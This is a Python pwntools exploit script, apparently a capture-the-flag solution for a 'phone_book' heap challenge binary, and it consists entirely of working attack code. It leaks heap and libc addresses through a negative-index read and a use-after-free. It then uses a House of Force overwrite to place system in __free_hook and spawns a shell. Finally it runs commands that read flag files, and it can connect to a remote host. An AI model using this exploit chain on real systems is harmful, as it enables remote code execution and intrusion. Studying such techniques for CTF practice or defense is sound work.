#!/usr/bin/env python3
# PhoneBook - House of Force -> __free_hook -> system("/bin/sh")
# bugs: signed index check (neg idx libc leak), name read overflow into next
#       chunk size field, delete doesn't null slot (count-- UAF bookkeeping)
# budget: 8 menu iterations, chain uses 7
import sys
from pwn import *

context.arch = "amd64"
context.log_level = "info"

BIN = "./phone_book"
LIBC = "./libc.so.6"

libc = ELF(LIBC, checksec=False)
FREE_HOOK = libc.symbols["__free_hook"]
SYSTEM = libc.symbols["system"]
stdout_ptr_slot_off = -8  # numbers[-8] == 0x202020 == stdout@BSS


def start():
    if len(sys.argv) > 1 and ":" in sys.argv[1]:
        host, port = sys.argv[1].split(":")
        return remote(host, int(port))
    return process(BIN)


io = start()
import pwnlib



def add(size, number, name):
    io.sendlineafter(b">> ", b"1")
    io.sendlineafter(b"data size: ", str(size).encode())
    io.sendlineafter(b"phone number: ", str(number).encode())
    io.sendafter(b"name: ", name)


def delete(idx):
    io.sendlineafter(b">> ", b"3")
    io.sendlineafter(b"index: ", str(idx).encode())


def show(idx):
    io.sendlineafter(b">> ", b"2")
    io.sendlineafter(b"index: ", str(idx).encode())
    io.recvuntil(b"name: ")
    name = io.recvline()[:-1]
    io.recvuntil(b"number: ")
    num = int(io.recvline().strip())
    return name, num


# op1: A with top-size = -1 via name overflow, number = "/bin/sh"
name = b"A" * 16 + p64(0xFFFFFFFFFFFFFFFF)
add(0x18, u64(b"/bin/sh\0"), name)

# op2: free A -> tcache, key(tcache ptr) at A+8
delete(0)

# op3: heap leak: dangling A key = tcache struct addr (name %s at A+8)
key_bytes, _ = show(0)
key = u64(key_bytes[:6].ljust(8, b"\0"))
heap_base = key - 0x10
A_mem = heap_base + 0x260  # first user chunk (empirical: tcache chunk = 0x260)
log.success("tcache  = %#x" % key)
log.success("heap    = %#x" % heap_base)
log.success("A_mem   = %#x" % A_mem)

# op4: libc leak: numbers[-6] = &_IO_2_1_stdin_ ; name %s = *(stdin+8)
#      = _IO_read_ptr = &_IO_2_1_stdin_._shortbuf (stdin+0x83), unbuffered
stdin_ptr_bytes, _ = show(-6)
stdin_file = u64(stdin_ptr_bytes[:6].ljust(8, b"\0")) - 0x83
libc.address = stdin_file - libc.symbols["_IO_2_1_stdin_"]
log.success("libc    = %#x" % libc.address)
assert libc.address & 0xFFF == 0, "bad libc leak"

free_hook = libc.address + FREE_HOOK
system = libc.address + SYSTEM
log.success("free_hook = %#x" % free_hook)
log.success("system    = %#x" % system)

# op5: House of Force. top chunk currently at A_chunk+0x20 = A_mem+0x10
# want next-top chunk = free_hook-0x18 (so mem = free_hook-8, name hits hook)
top_chunk = A_mem + 0x10
nb = (free_hook - 0x18) - top_chunk
assert nb % 0x10 == 0, "nb misaligned: %#x" % nb
size = nb - 0x10
add(size, u64(b"/bin/sh\0"), b"pad\n")

# op6: malloc -> free_hook-8 ; write system into __free_hook via name
add(0x28, 0, p64(system)[:6])

# op7: trigger: free(slot0) -> system("/bin/sh")
io.sendlineafter(b">> ", b"3")
io.sendlineafter(b"index: ", b"0")

io.sendline(b"echo PWNED; ls; cat flag* /flag* 2>/dev/null; id")
io.interactive()
